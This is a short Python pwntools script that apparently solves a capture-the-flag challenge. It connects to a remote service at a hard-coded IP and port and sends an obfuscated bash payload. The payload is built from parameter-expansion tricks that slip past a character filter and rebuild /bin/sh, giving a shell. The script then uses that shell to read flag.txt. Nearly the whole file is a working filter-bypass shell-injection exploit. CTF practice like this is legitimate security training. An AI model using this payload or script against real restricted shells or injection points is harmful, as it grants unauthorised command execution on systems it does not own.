from pwn import *

def solve():
    # Connect to the remote challenge (update host/port if needed)
    r = remote('13.127.119.28', 1337)
    
    # Wait for the shell prompt
    r.recvuntil(b"Nash> ")
    print("[+] Prompt received. Sending crafted bash payload...")

    # The payload that bypasses the regex, builds /bin/sh dynamically, and executes it
    payload = "_=;__=${#_};___=:;____=${#___};_____=~;______=${_____:__:____};_______=${_____:____:____};${______}???${______}?${_______}"
    r.sendline(payload.encode())

    # The script evaluates our payload and drops us into /bin/sh.
    # The PATH environment variable is empty, so we must use the absolute path to execute cat.
    print("[+] Dropped into /bin/sh! Executing cat...")
    r.sendline(b"/bin/cat flag.txt")
    
    # Read and print the flag
    response = r.recvall(timeout=2).decode().strip()
    
    print("\n--- Output ---")
    print(response)
    print("--------------\n")

if __name__ == "__main__":
    solve()